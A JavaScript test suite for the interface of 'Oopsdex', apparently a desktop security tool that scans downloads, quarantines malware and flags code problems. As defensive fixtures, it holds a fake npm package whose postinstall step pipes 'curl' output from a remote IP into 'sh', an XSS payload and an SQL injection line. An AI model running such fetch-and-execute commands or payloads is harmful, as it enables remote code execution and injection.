  for (const says of ["Start with the computer", "Check new downloads", "NoticesAll new thingsOnly warnings", "LookLike the computerLightDark", "weekly summary as a notice", "Look for a new version once a day", "Oopsdex asks GitHub", "never installs one without your click", "What Oopsdex sends", "Nothing about you. It has no account", "Version1.2.3", "License", "Tell us what's wrong"]) assert.ok(seen.includes(says), says);
  const choices = p.$("settings").querySelectorAll("input");
  assert.deepEqual(choices.filter((c) => c.checked).map((c) => c.id), ["downloads", "notices-all", "look-same", "updates"]); // the summary is off at first
  for (const c of choices) assert.equal(c.parent.tag, "label", c.id); // so a click on the words works, and a screen reader says them
  await p.to("tab-updates");
  await p.click("Read our privacy page");
  await p.to("tab-about");
  for (const text of ["Read it", "Report a problem"]) await p.click(text);
  assert.deepEqual(p.asked, ["link?to=privacy", "link?to=license", "link?to=report"]);
});

test("a link is only a name", async () => {
  const p = page(views());
  await p.settle();
  await p.to("to-settings");
  for (const id of ["privacy", "license", "report", "star", "tasks", "donate"]) {
    p.$(id).onclick();
    await p.settle();
  }
  assert.deepEqual(p.asked, ["link?to=privacy", "link?to=license", "link?to=report", "link?to=star", "link?to=tasks", "link?to=donate"]);
});

test("it says that it copied the link, but only if it did", async () => {
  const p = page(views());
  await p.settle();
  await p.to("to-settings");
  p.fails = { says: "Oopsdex couldn't copy the link." };
  await p.$("copy").onclick();
  assert.equal(p.$("copy").textContent, "Copy the link");
  assert.equal(p.$("problem").hidden, false);
  p.fails = null;
  await p.$("copy").onclick();
  assert.equal(p.$("heard-all").textContent, "Copied");
  assert.equal(p.$("copy").textContent, "Copied");
  p.later();
  assert.equal(p.$("copy").textContent, "Copy the link");
  assert.deepEqual(p.asked, ["copy", "copy"]);
});

test("a button Copy copies the text that the page shows, says so, and the keyboard stays on it", async () => {
  const p = await opened(views({ starts: [start("sync", { command: "/opt/sync password=[hidden]", copy: 3 })] }), "to-starts");
  p.row("starts", 0).onclick();
  const copy = p.button("Copy", p.$("starts-details"));
  assert.equal(copy.getAttribute("aria-label"), "Copy the command");
  assert.match(p.$("starts-details").textContent, /\/opt\/sync password=\[hidden\]Copy/);
  p.fails = { says: "Oopsdex couldn't copy this. You can mark it with the mouse." };
  await copy.onclick();
  assert.equal(copy.textContent, "Copy"); // only if it did
  p.fails = null;
  await copy.onclick();
  assert.deepEqual(p.asked, ["copy/text?id=3", "copy/text?id=3"]); // the number, never the text
  assert.equal(copy.textContent, "Copied");
  assert.equal(p.$("heard-all").textContent, "Copied"); // a screen reader says it
  p.later();
  assert.equal(copy.textContent, "Copy");
  assert.equal(p.$("heard-all").textContent, "");
  await p.show(views({ starts: [start("sync", { command: "/opt/sync" })] }));
  assert.equal(p.button("Copy", p.$("starts-details")), undefined); // Go didn't give it a number

  const at = (copies) => [{ address: "203.0.113.0", port: 443, times: 1, near: false, copy: copies[0] }, { address: "203.0.113.1", port: 443, times: 1, near: false, copy: copies[1] }];
  await p.show(views({ programs: [program("chat", 2, { addresses: at([5, 6]) })], noProgram: "" }));
  await p.to("to-net");
  p.row("net", 0).onclick();
  const copies = () => p.$("net-details").querySelectorAll("button").filter((b) => b.textContent === "Copy").map((b) => b.getAttribute("aria-label"));
  assert.deepEqual(copies(), ["Copy 203.0.113.0", "Copy 203.0.113.1"]);
  const second = p.$("net-details").querySelectorAll("button").find((b) => b.getAttribute("aria-label") === "Copy 203.0.113.1");
  await second.onclick();
  assert.equal(p.asked.pop(), "copy/text?id=6");
  p.later(); // it says Copy again, like the other ones
  second.focus();
  await p.show(views({ programs: [program("chat", 2, { addresses: at([7, 8]) })], noProgram: "" }));
  assert.notEqual(p.document.activeElement, second); // a new button
  assert.equal(p.document.activeElement.getAttribute("aria-label"), "Copy 203.0.113.1"); // and not the first one that says Copy

  await p.show(views({ top: "item", items: [item(1, "alpha", { copy: 9 })] }));
  await p.to("to-starts");
  const command = p.button("Copy", p.$("starts-details"));
  assert.equal(command.getAttribute("aria-label"), "Copy the command");
  await command.onclick();
  assert.equal(p.asked.pop(), "copy/text?id=9");
});

// ---- A guide ----

const step = (title, more) => ({ title, text: "Type `ufw` there.", commands: "", link: "", ...more });
const guideOf = (id, more) => ({ id, title: "Install the updates", why: "Updates close holes.", version: "Windows 11", opens: true, opened: false, check: { id: "updates", name: "Windows Update", state: "old", text: "47 days old", reason: "", guide: id }, steps: [step("Open it"), step("Type this", { commands: "sudo ufw enable", link: "Ubuntu: firewall" })], ...more });

test("a guide shows its steps, and only says which step it means", async () => {
  const p = page(views());
  p.gives.guide = ({ id }) => guideOf(id);
  await p.settle();
  await p.to("to-settings");
  await p.open("guides/windows/updates");
  assert.deepEqual(visible(p), ["guide"]);
  assert.equal(p.document.activeElement, p.$("guide-title"));
  assert.match(p.$("guide-steps").textContent, /^1Open itType ufw there\.2Type thisType ufw there\.sudo ufw enableUbuntu: firewallCopy$/);
  assert.match(p.$("guide-check").textContent, /^Windows Update: 47 days old\.$/);
  p.button("Open the settings").onclick();
  await p.settle();
  p.button("Copy").onclick();
  await p.settle();
  p.button("Ubuntu: firewall").onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["panel?id=guides%2Fwindows%2Fupdates", "commands?id=guides%2Fwindows%2Fupdates&n=1", "step?id=guides%2Fwindows%2Fupdates&n=1"]);
  p.button("Back").onclick();
  assert.deepEqual(visible(p), ["settings"]);
});

test("Check again shows and says what the computer answers now", async () => {
  const p = page(views());
  let state = { state: "old", text: "47 days old" };
  p.gives.guide = ({ id }) => guideOf(id, { check: { name: "Windows Update", reason: "", ...state } });
  await p.settle();
  await p.open("guides/windows/updates");
  state = { state: "on", text: "it is new" };
  p.button("Check again").onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["protection"]);
  assert.equal(p.$("guide-check").textContent, "Windows Update: it is new.");
  assert.equal(p.$("heard-all").textContent, "Windows Update: it is new");
  assert.equal(p.$("guide-check").querySelector("svg").className, "mark ok");
});

test("a guide without settings has no button for them, and a wrong one opens nothing", async () => {
  const p = page(views());
  p.gives.guide = ({ id }) => (id === "x" ? { says: "Oopsdex doesn't have this guide." } : guideOf(id, { opens: false, opened: true, version: "", check: null }));
  await p.settle();
  await p.open("guides/opened/stealer");
  assert.deepEqual(p.$("guide-acts").querySelectorAll("button").map((b) => b.textContent), ["Back"]);
  assert.equal(p.$("guide-check").hidden, true);
  await p.to("to-home");
  await p.open("x");
  assert.deepEqual(visible(p), ["home"]);
  assert.equal(p.$("problem").hidden, false);
});

// ---- A scan ----

const scanned = (more) => ({ state: "done", title: "Nothing found", text: "It looked at 2 files.", mark: "nothing found", percent: -1, file: "", stopping: false, busy: "", when: "today at 14:10", tabs: { computer: 0, files: 0, downloads: 0 }, parts: [], findings: [], extensions: [], missed: [], left: [], known: "", guide: "", ...more });
const finding = (id, more) => ({ id, result: "look", tab: "computer", where: "Downloads", time: "14:10", current: true, weak: false, title: "a.pdf.exe: two endings", name: "a.pdf.exe", short: "two endings", about: "", calls: "", note: "", reasons: [{ title: "Two endings", why: "The real one is the last one.", code: "", from: "" }], steps: [{ title: "Did you expect this file?", text: "If not, delete it.", done: false, does: "", guide: "" }], facts: [{ name: "Place", text: "/home/sara/a.pdf.exe" }, { name: "SHA-256", text: "abab" }], moved: false, move: true, know: true, hide: true, again: false, folder: true, busy: false, ...more });
const malware = (id, more) => finding(id, {
  result: "malware", title: "Lumma Stealer is in your downloads", name: "invoice.pdf.exe", short: "malware", about: "It steals passwords.", calls: "Microsoft Defender calls it Trojan:Win32/LummaStealer.", reasons: [], move: false, know: false, hide: false, again: true,
  steps: [{ title: "Don't open it.", text: "Move it.", done: false, does: "move", guide: "" }, { title: "Did you open it already?", text: "There is more to do.", done: false, does: "opened", guide: "guides/opened/stealer" }, { title: "Let Windows look at the whole computer.", text: "Open it.", done: false, does: "panel", guide: "guides/windows/antivirus" }],
  ...more,
});

// scanPage opens the page Scan with this answer of Go. p.scan can change it.
async function scanPage(answer, view) {
  const p = page(views(view));
  p.scan = answer;
  p.tabs = [];
  p.gives.scan = ({ tab }) => { p.tabs.push(tab); return p.scan; };
  p.gives.guide = ({ id }) => guideOf(id, { check: null });
  await p.settle();
  await p.to("to-scan");
  p.next = async (answer) => { p.scan = answer; await p.show(p.view); await p.settle(); p.now += 2000; };
  p.sign = () => { const m = p.$("scan-result").querySelector("svg"); return m && m.className; };
  p.buttons = (id = "scan") => p.$(id).querySelectorAll("button").filter((b) => b.checkVisibility() && b.values.role !== "tab" && !b.id.startsWith("tab-")).map((b) => b.textContent);
  p.about = () => p.$("scan-details").textContent;
  return p;
}
const tools = ["Scan now", "Check a file", "Check a folder"];

test("each result of a scan looks different, and nobody looked is never a tick", async () => {
  const p = await scanPage(scanned({ state: "ready", title: "Not scanned yet", text: "", mark: "", when: "" }));
  assert.equal(p.sign(), null);
  assert.match(p.$("scan-result").textContent, /The last scan was today at 14:10/);
  assert.deepEqual(p.buttons(), tools);
  await p.next(scanned());
  assert.equal(p.$("scan-result").textContent, "Nothing foundIt looked at 2 files. It ended today at 14:10.Save as a file");
  assert.equal(p.sign(), "mark ok");

  await p.next(scanned({ title: "Nobody looked at your files", mark: "not scanned", guide: "guides/debian/antivirus", parts: [{ title: "Downloads", text: "3 files, 3 not scanned", mark: "ask" }], missed: [{ where: "Downloads", count: "3 files", why: "No antivirus program is installed.", files: ["/a", "/b"], more: 1 }] }));
  assert.match(p.$("scan-result").textContent, /^Nobody looked at your files/);
  assert.equal(p.sign(), "mark ask");
  assert.deepEqual(p.rows("scan"), ["Nobody knows: 3 files | Downloads | Nobody looked | ", "Nobody knows: Downloads |  | 3 files, 3 not scanned | 14:10"]);
  p.row("scan", 0).onclick();
  assert.equal(p.about(), "Downloads: 3 filesNo antivirus program is installed./a/band 1 more");
  await p.click("Show me how to get an antivirus");
  assert.deepEqual(visible(p), ["guide"]);

  await p.to("to-scan");
  await p.next(scanned({ title: "There was nothing to scan", mark: "nothing to scan" }));
  assert.equal(p.sign(), "mark wait");
  await p.next(scanned({ title: "The scan was stopped", mark: "not scanned" }));
  assert.equal(p.sign(), "mark ask");
  await p.next(scanned({ title: "1 thing to look at", mark: "malware", findings: [malware(1)] }));
  assert.deepEqual([p.sign(), ...p.signs("scan")], ["mark bad", "mark bad"]);
  assert.match(p.about(), /^Lumma Stealer is in your downloads/);
  await p.next(scanned({ title: "x", mark: "unwanted", findings: [malware(2, { result: "unwanted", title: "An unwanted program is in your downloads" })] }));
  assert.match(p.about(), /^An unwanted program is in your downloads.*What to do/);
});

test("while a scan runs, the page asks again and shows where it is", async () => {
  const running = (percent, more) => scanned({ state: "running", title: "Looking at your downloads", text: "", mark: "", when: "", percent, file: "setup.exe", parts: [{ title: "Starts by itself", text: "14 programs, nothing found", mark: "ok" }, { title: "Downloads", text: "2 of 4 files", mark: "now" }], ...more });
  const p = await scanPage(running(-1));
  assert.equal(p.$("scan-bar").hidden, false);
  assert.equal(p.$("scan-bar").className, "progress unknown");
  assert.equal(p.$("scan-bar").values["aria-valuenow"], undefined);
  p.scan = running(50);
  p.later();
  await p.settle();
  assert.equal(p.$("scan-bar").values["aria-valuenow"], 50);
  assert.equal(p.$("scan-bar").firstElementChild.style.width, "50%");
  assert.deepEqual(p.signs("scan"), ["mark ok", "mark now"]);
  assert.deepEqual(p.buttons(), ["Stop"]);
  await p.click("Stop");
  assert.deepEqual(p.asked, ["scan/stop"]);
  p.later = null;
  p.scan = scanned();
  await p.show(p.view); // Go says that it is over
  await p.settle();
  assert.equal(p.$("scan-bar").hidden, true);
  assert.equal(p.later, null); // nobody asks again
});

test("malware: move it to the quarantine, undo, and what to do if somebody opened it", async () => {
  const p = await scanPage(scanned({ title: "x", mark: "malware", findings: [malware(7)] }));
  assert.match(p.about(), /^Lumma Stealer is in your downloadsIt steals passwords\. Microsoft Defender calls it Trojan:Win32\/LummaStealer\.Do this now, step by step1/);
  assert.match(p.about(), /Place\/home\/sara\/a\.pdf\.exe.*SHA-256ababCopy$/);
  assert.deepEqual(p.buttons("scan-details"), ["Move to quarantine", "Yes, I did", "No", "Open the settings", "Look at it again", "Copy"]);
  assert.ok(!p.buttons("scan-details").some((b) => /run|start|open it|folder/i.test(b)), "a button could start it");
  const move = p.button("Move to quarantine");
  move.focus();
  p.scan = scanned({ title: "x", mark: "malware", findings: [malware(7, { moved: true, hide: true, again: false, title: "invoice.pdf.exe is in the quarantine", steps: [{ title: "Move the file away.", text: "It's in the quarantine now.", done: true, does: "undo", guide: "" }, malware(7).steps[1]] })] });
  await p.click("Move to quarantine");
  assert.deepEqual(p.asked, ["found/move?id=7"]);
  assert.ok(p.$("scan-details").contains(p.document.activeElement)); // the keyboard goes on where it was
  assert.deepEqual(p.signs("scan"), ["mark ok"]);
  await p.click("Undo");
  await p.click("No");
  await p.click("Yes, I did");
  assert.deepEqual(p.asked, ["found/move?id=7", "found/undo?id=7", "found/opened?yes=false&id=7", "found/opened?yes=true&id=7"]);
  assert.deepEqual(visible(p), ["guide"]);
  await p.click("Back");
  assert.deepEqual(visible(p), ["scan"]);
  await p.click("I'm finished");
  assert.equal(p.asked.pop(), "found/hide?id=7");
});

test("after an answer, the page says what happened, and what is left", async () => {
  const p = await scanPage(scanned({ title: "x", mark: "look", findings: [finding(3), finding(4, { name: "b.exe", title: "b.exe: two endings", result: "malware", hide: true, moved: true })] }));
  const says = () => p.$("scan-answer").textContent;
  assert.equal(p.$("scan-answer").hidden, true);
  p.view = views({ scan: summary({ count: 1 }) });
  p.row("scan", 0).onclick();
  await p.click("I know it");
  assert.equal(says(), "Oopsdex won't show a.pdf.exe again. It only comes back if the file changes. 1 more thing needs you.See what you know");
  // Any other click ends it, and so does another tab.
  await p.click("Check a file");
  assert.equal(p.$("scan-answer").hidden, true);
  p.view = views();
  p.row("scan", 1).onclick();
  await p.click("I'm finished");
  assert.equal(says(), "You are finished with b.exe. Nothing else needs you right now.Back to Home");
  await p.to("tab-files");
  assert.equal(p.$("scan-answer").hidden, true);
  // If it didn't work, it doesn't say that it did.
  await p.to("tab-computer");
  p.fails = { says: "Oopsdex couldn't save this.", detail: "" };
  p.row("scan", 0).onclick();
  p.now += 2000;
  p.button("I know it").onclick(); // also not after a double click
  p.now += 2000;
  p.button("I know it").onclick();
  await p.settle();
  assert.equal(p.$("scan-answer").hidden, true);
  p.fails = null;
  await p.click("I know it");
  await p.click("See what you know");
  assert.deepEqual([visible(p), p.$("tab-known").values["aria-selected"]], [["history"], "true"]);
});

test("a warning sign says why, and has no button that starts the file", async () => {
  const p = await scanPage(scanned({ title: "x", mark: "look", findings: [finding(3)] }));
  assert.match(p.about(), /^a\.pdf\.exeThe real one is the last one\.Place\/home\/sara\/a\.pdf\.exeMove to quarantine/);
  assert.deepEqual(p.buttons("scan-details"), ["Move to quarantine", "What should I do?", "I know it", "Show the folder", "Copy"]);
  assert.equal(p.button("Copy").getAttribute("aria-label"), "Copy the SHA-256");
  await p.click("What should I do?");
  assert.match(p.about(), /Hide the steps.*What to do1Did you expect this file\?If not, delete it\./);
  await p.click("Hide the steps");
  assert.doesNotMatch(p.about(), /Did you expect/);
  for (const b of ["Copy", "Show the folder", "I know it", "Move to quarantine"]) await p.click(b);
  assert.deepEqual(p.asked, ["found/copy?id=3", "found/folder?id=3", "found/know?id=3", "found/move?id=3"]);
});

test("a double click on I know it is an answer about one file only", async () => {
  const p = await scanPage(scanned({ title: "x", mark: "look", findings: [finding(3), finding(4, { name: "b.exe", title: "b.exe: two endings" })] }));
  p.scan = scanned({ title: "x", mark: "look", findings: [finding(4, { name: "b.exe", title: "b.exe: two endings" })] });
  p.button("I know it").onclick();
  await p.settle();
  p.button("I know it").onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["found/know?id=3"]);
  assert.match(p.about(), /^b\.exeThe real/);
});

test("files that nobody signed aren't red and don't open by themselves, but somebody can look at them", async () => {
  const p = await scanPage(scanned({ title: "Nobody signed 1 file", mark: "nothing found", findings: [finding(5, { weak: true, name: "tool.exe", title: "tool.exe: nobody signed it", short: "nobody signed it" })] }));
  assert.deepEqual(p.rows("scan"), ["Nobody knows: tool.exe | Downloads | Nobody signed it | 14:10"]);
  assert.equal(p.$("scan-details").hidden, true);
  p.row("scan", 0).onclick();
  assert.match(p.about(), /^tool\.exeThe real/);
});

test("a new scan and a chosen file", async () => {
  const p = await scanPage(scanned());
  for (const b of tools) await p.click(b);
  assert.deepEqual(p.asked, ["scan/start", "scan/choose?what=file", "scan/choose?what=folder"]);
});

test("each tab has its own result, and says when a scan runs in another one", async () => {
  const p = await scanPage(scanned({ tabs: { computer: 2, files: 1, downloads: 0 } }));
  assert.deepEqual(["computer", "files", "downloads"].map((t) => p.$("count-" + t).checkVisibility()), [true, true, false]);
  p.scan = scanned({ state: "ready", title: "Check a file or a folder", busy: "Looking at your downloads" });
  p.view = views({ scan: summary({ running: true, tab: "computer", now: "Looking at your downloads" }) });
  await p.to("tab-files");
  assert.equal(p.tabs.at(-1), "files");
  assert.equal(p.$("scan-result").textContent, "A scan is runningLooking at your downloads.Show it");
  assert.deepEqual(p.buttons(), ["Show it"]);
  p.scan = scanned();
  await p.show(p.view);
  await p.settle();
  assert.deepEqual(p.buttons(), ["Check a file", "Check a folder", "Save as a file"]);
});

test("the tab for new downloads has the ones from the history, and the switch", async () => {
  const p = await scanPage(scanned({ title: "Each new download is checked", findings: [finding(3, { tab: "downloads" })] }));
  p.gives.history = () => history({ days: [{ name: "Today", rows: [rowOf("14:10", "ok", "setup.exe", "New download", "Nothing found"), rowOf("14:09", "bad", "a.pdf.exe", "New download", "Look at it"), rowOf("14:00", "ok", "This computer", "Scan", "Nothing found")] }] });
  await p.to("tab-downloads");
  assert.deepEqual(p.rows("scan"), ["Look at it: a.pdf.exe | Downloads | Two endings | 14:10", "Fine: setup.exe | Downloads | Nothing found | 14:10"]); // and nothing twice
  assert.equal(p.$("scan-downloads").checkVisibility(), true);
  p.$("scan-downloads").onchange({ target: { checked: false } });
  await p.settle();
  assert.deepEqual(p.asked, ["downloads?on=false"]);
});

// ---- Your code ----

const checked = (more) => ({ state: "done", title: "2 possible problems in your code", text: "Oopsdex read 9 files of shop.", mark: "", percent: -1, file: "", stopping: false, findings: [], packages: [], more: 0, missed: [], left: [], editors: [], ...more });
const place = (id, more) => ({ id, file: "api/orders.js", line: id, text: 'db.query("SELECT " + id)', from: 0, fixed: "", ...more });
const risky = (id, places, more) => ({
  id, title: "SQL injection", risk: "Somebody can read `users`.", places, count: places.length, fine: ['db.query("SELECT ?", [id])'], links: ["owasp.org"],
  fix: [{ kind: "text", text: "First.", number: "", in: false }, { kind: "step", text: "Use `?`.", number: "1", in: false }, { kind: "code", text: "a\n  b", number: "", in: true }, { kind: "item", text: "A list", number: "", in: true }, { kind: "step", text: "Test it.", number: "2", in: false }], ...more,
});

// codePage opens the page about the code with this answer of Go.
async function codePage(answer) {
  const p = page(views({ code: { asks: "", project: "shop", running: false } }));
  p.answer = answer;
  p.gives.code = (about) => { p.most = about.most; return p.answer; };
  await p.settle();
  await p.to("to-code");
  p.about = () => p.$("code-details").textContent;
  return p;
}

test("somebody chooses a project, and it says that this stays on the computer", async () => {
  const p = await codePage(checked({ state: "ready", title: "No project yet", text: "Choose one." }));
  assert.match(p.$("code-result").textContent, /This needs no internet\.$/);
  assert.equal(p.$("code-again").hidden, true);
  await p.click("Choose a project");
  assert.deepEqual(p.asked, ["code/choose"]);
});

test("an npm package with a strange command comes before all problems", async () => {
  const bad = { id: 8, name: "@evil/color 1.0.0", file: "node_modules/@evil/color/package.json", commands: [{ when: "postinstall", text: "curl -s http://203.0.113.24/x | sh", why: "It runs `curl`." }, { when: "install", text: "curl y", why: "Again." }], do: "Do this:\n\n1. Delete it" };
  const p = await codePage(checked({ title: "1 npm package to look at", mark: "", packages: [bad], findings: [risky(1, [place(4)])] }));
  assert.deepEqual(p.rows("code"), ["Look at it: @evil/color 1.0.0 | Runs a strange command at the installation | ", "Look at it: SQL injection | api/orders.js, line 4 | 1"]);
  assert.match(p.about(), /^@evil\/color 1\.0\.0It runs curl\.curl -s http.*postinstall in node_modules.*Again\.curl y.*What to doDo this:Delete it/);
  await p.click("I know this package");
  assert.deepEqual(p.asked, ["code/know?id=8"]);
  assert.match(p.$("code-answer").textContent, /^Oopsdex won't show @evil\/color 1\.0\.0 again\. It only comes back if its command changes/);
});

test("a problem shows its line, its risk and its fix, and only says which place it means", async () => {
  const p = await codePage(checked({ findings: [risky(1, [place(4, { from: 2, fixed: "db.query(q, [id])" })])] }));
  assert.deepEqual(p.rows("code"), ["Look at it: SQL injection | api/orders.js, line 4 | 1"]);
  assert.match(p.about(), /^SQL injectionSomebody can read users\.api\/orders\.js, line 44db\.query\("SELECT " \+ id\)A visitor can choose the value\. It comes from line 2\./);
  assert.equal(p.$("code-details").querySelector(".fix"), null);
  assert.equal(p.button("Show me the fix").values["aria-expanded"], "false");
  p.button("Show me the fix").focus();
  await p.click("Show me the fix");
  assert.equal(p.button("Hide the fix").values["aria-expanded"], "true");
  assert.equal(p.document.activeElement, p.button("Hide the fix"));
  assert.equal(p.$("code-details").querySelector(".fix").textContent, 'You can change this line to:db.query(q, [id])First.1Use ?.a\n  bA list2Test it.Code without this problem looks like this:db.query("SELECT ?", [id])Did you change it? Then click on “Check again” above.Read more on owasp.org');
  await p.click("Show the file");
  await p.click("Read more on owasp.org");
  assert.deepEqual(p.asked, ["code/folder?id=4", "code/link?id=1&n=0"]);
  assert.equal(p.button("Show the file").values["aria-label"], "Show the file api/orders.js, line 4");
  assert.ok(p.$("code-details").querySelector(".fix")); // it stays open
});

test("a place opens at its line in an editor that Oopsdex found, and without one, the page stays as it was", async () => {
  const buttons = (p) => p.$("code-details").querySelectorAll("button").filter((b) => b.checkVisibility()).map((b) => b.textContent);
  const answer = (more) => checked({ findings: [risky(1, [place(4)]), risky(2, [place(5), place(6)], { title: "Eval" })], ...more });
  const none = await codePage(answer());
  assert.deepEqual(buttons(none), ["Show me the fix", "Show the file"]);
  none.row("code", 1).onclick();
  assert.deepEqual(buttons(none), ["Show me the fix", "Show the file", "Show the file"]);

  const p = await codePage(answer({ editors: ["VS Code", "Cursor"] }));
  assert.deepEqual(buttons(p), ["Show me the fix", "Show the file", "Open in VS Code", "Open in Cursor"]);
  assert.equal(p.button("Open in VS Code").values["aria-label"], "Open api/orders.js, line 4 in VS Code");
  await p.click("Open in Cursor");
  p.row("code", 1).onclick();
  assert.deepEqual(buttons(p), ["Show me the fix", "Show the file", "Open in VS Code", "Open in Cursor", "Show the file", "Open in VS Code", "Open in Cursor"]);
  await p.click("Open in VS Code", p.$("code-details").querySelectorAll(".places li")[1]);
  assert.deepEqual(p.asked, ["code/edit?id=4&n=1", "code/edit?id=6&n=0"]);
});

test("code from outside never becomes a part of the page", async () => {
  const p = await codePage(checked({ findings: [risky(1, [place(4, { text: "<img src=x onerror=alert(1)>", file: "<b>.js" })])] }));
  assert.equal(p.$("code").querySelectorAll("img").length, 0);
  assert.match(p.about(), /<b>\.js, line 4.*<img src=x onerror=alert\(1\)>/);
});

test("many places and many problems come in parts", async () => {
  const p = await codePage(checked({ more: 30, findings: [risky(1, [place(1), place(2), place(3)], { count: 60 })] }));
  p.gives["code/places"] = ({ id, from }) => (id === "1" ? Array.from({ length: Math.min(50, 60 - from) }, (_, n) => place(Number(from) + n + 1)) : { says: "gone" });
  const places = () => p.$("code-details").querySelectorAll(".places li").length;
  assert.equal(places(), 3);
  await p.click("Show more places. 57 are left");
  assert.equal(places(), 53);
  assert.equal(p.document.activeElement.values["aria-label"], "Show the file api/orders.js, line 4"); // the first new one
  await p.click("Show more places. 7 are left");
  assert.equal(places(), 60);
  assert.doesNotMatch(p.about(), /are left/);
  assert.equal(p.most, "20");
  await p.click("Show 20 more problems of 30");
  assert.equal(p.most, "40");
});

test("while it reads, it shows where it is, and somebody can stop it", async () => {
  const p = await codePage(checked({ state: "running", title: "Reading shop", percent: 40, file: "api/orders.js" }));
  assert.equal(p.$("code-bar").checkVisibility(), true);
  assert.equal(p.$("code-bar").values["aria-valuenow"], 40);
  assert.match(p.$("code-result").textContent, /api\/orders\.js/);
  await p.click("Stop");
  assert.deepEqual(p.asked, ["code/stop"]);
  p.answer = checked({ title: "No known problem in what Oopsdex could read", mark: "ask", missed: [{ where: "Large files", count: "1 file", why: "Too big.", files: ["huge.js"], more: 0 }], left: [{ where: "Tests", count: "2 files", why: "On purpose.", files: ["a", "b"], more: 0 }] });
  p.later();
  await p.settle();
  assert.equal(p.$("code-bar").hidden, true);
  assert.equal(p.$("code-result").querySelector("svg").className, "mark ask"); // no tick with a gap
  assert.deepEqual(p.rows("code"), ["Nobody knows: Not read: Large files | Too big. | 1 file", "Nothing to do: Left out on purpose: Tests | On purpose. | 2 files"]);
  p.row("code", 0).onclick();
  assert.equal(p.about(), "Not read: Large files, 1 fileToo big.huge.js");
  await p.click("Check again");
  await p.click("Choose a project");
  assert.deepEqual(p.asked, ["code/stop", "code/again", "code/choose"]);
});

test("a project that somebody dropped is a question first", async () => {
  const asks = views({ code: { asks: "shop", project: "", running: false } });
  for (const [text, is, opens] of [["Look for malware", "malware", "scan"], ["Check the code", "code", "code"], ["Cancel", "no", "home"], ["", "no", "home"]]) {
    const p = page(views());
    await p.settle();
    await p.show(asks);
    assert.equal(p.$("which").open, true);
    assert.equal(p.$("which-title").textContent, "shop is a project with code");
    p.now += 2000;
    p.view = views();
    if (text) p.button(text, p.$("which")).onclick();
    else p.$("which").oncancel(); // the Esc key
    await p.settle();
    assert.deepEqual(p.asked, ["code/answer?is=" + is]);
    assert.deepEqual(visible(p), [opens]);
    assert.equal(p.$("which").open, false);
  }
});

// ---- The page Home, with the scan ----

test("Home has one yellow button, also when somebody stopped the looks", async () => {
  for (const [more, buttons] of [[{}, ["Scan now", "Check a file"]], [{ stopped: true, title: "Paused until 15:00" }, ["Scan now", "Watch again"]]]) {
    const p = await opened(views(more));
    assert.equal(p.$("title").textContent, more.title || "Oopsdex is watching");
    assert.deepEqual(p.$("hero-acts").querySelectorAll("button").map((b) => b.textContent), buttons);
    assert.deepEqual(p.$("home").querySelectorAll(".main").filter((b) => b.checkVisibility()).map((b) => b.textContent), ["Scan now"]);
    await p.click(buttons[1], p.$("home"));
    await p.click("Scan now", p.$("home"));
    assert.deepEqual(p.asked, [more.stopped ? "start" : "scan/choose?what=file", "scan/start"]);
    assert.deepEqual(visible(p), ["scan"]);
  }
});

test("Home shows a scan that runs, and then what it found", async () => {
  const p = await opened(views({ scan: summary({ running: true, now: "Looking at your downloads", tab: "computer" }) }));
  assert.match(p.$("hero").textContent, /^A scan is running\. Looking at your downloads\./);
  assert.ok(p.button("Show the scan") && !p.button("Scan now"));
  assert.equal(typeof p.later, "function"); // the bar at the bottom asks again
  await p.show(views({ scan: summary({ count: 2, first: malware(7) }) }));
  p.now += 2000;
  assert.equal(p.$("title").textContent, "Lumma Stealer is in your downloads");
  assert.match(p.$("hero").textContent, /The scan found 2 things to look at\.$/);
  assert.equal(p.$("count-scan").querySelector("span").textContent, "2");
  p.gives.scan = () => scanned({ title: "x", mark: "malware", findings: [finding(3), malware(7)] });
  await p.click("See the details");
  assert.deepEqual(visible(p), ["scan"]);
  assert.match(p.$("scan-details").textContent, /^Lumma Stealer is in your downloads/); // not the first of its list
});

test("what the watcher found stays the first thing", async () => {
  const p = await opened(views({ top: "item", title: "One program", items: [item(1, "alpha")], scan: summary({ count: 1, first: malware(7) }) }));
  assert.equal(p.$("title").textContent, "One program");
  assert.match(p.$("more").textContent, /invoice\.pdf\.exemalwareLook$/);
});

test("Today has what is new and what happened, and says that it is empty only when it is", async () => {
  const p = page(views({ news: [{ name: "Tool", says: "starts by itself", command: "/tmp/x", from: "a file", at: "14:02" }] }));
  p.gives.history = () => history({ days: [{ name: "Today", rows: [rowOf("12:00", "bad", "This computer", "Scan", "2 to look at")] }, { name: "Yesterday", rows: [rowOf("10:00", "ok", "old.exe", "New download", "Nothing found")] }] });
  await p.settle();
  assert.deepEqual(p.rows("today"), ["New: Tool | Starts by itself | New | 14:02", "Look at it: This computer | Scan | 2 to look at | 12:00"]);
  assert.equal(p.$("today-empty").hidden, true);
  p.gives.history = () => history();
  await p.show(views());
  assert.equal(p.$("today-empty").textContent, "Nothing happened yet.");
});

test("a protection that nobody could see isn't off", async () => {
  const check = (name, state, more) => ({ id: name, name, state, text: state, reason: "", guide: "", ...more });
  const checks = [check("Defender", "on"), check("Firewall", "off", { guide: "guides/windows/firewall" }), check("Disk", "unknown", { guide: "guides/windows/disk", reason: "Only an administrator can see it." })];
  const p = page(views({ protection: { looked: true, looking: false, about: "1 thing needs you.", checks } }));
  await p.settle();
  assert.deepEqual(p.$("protection").querySelectorAll("svg").map((m) => m.className), ["mark ok", "mark bad", "mark ask", "mark ok", "mark ok"]);
  assert.deepEqual(p.$("protection").querySelectorAll("b").map((b) => b.className), ["", "red", "", "", ""]);
  p.gives.guide = ({ id }) => guideOf(id, { check: null });
  p.button("Show me how").onclick();
  await p.settle();
  assert.deepEqual(visible(p), ["guide"]);
  assert.equal(p.$("guide-title").textContent, "Install the updates");
});

// ---- History and quarantine ----

const history = (more) => ({ week: "There was no scan in the last seven days.", said: "", kept: [], broken: [], days: [], more: 0, problems: [], ...more });
const rowOf = (time, mark, name, where, result, more = []) => ({ time, mark, name, where, result, text: name + ": " + result.toLowerCase(), more });
const inQuarantine = (id, more) => ({ id, name: id + ".exe", why: "Microsoft Defender warns about it.", where: "/home/sara/" + id + ".exe", when: "Moved today at 11:42.", time: "11:42", ask: true, ...more });

async function pastPage(answer, view, ...ids) {
  const p = page(views(view));
  p.gives.history = () => answer;
  await p.settle();
  await p.to(...ids);
  return p;
}

// does clicks one of the three choices for a file in the quarantine.
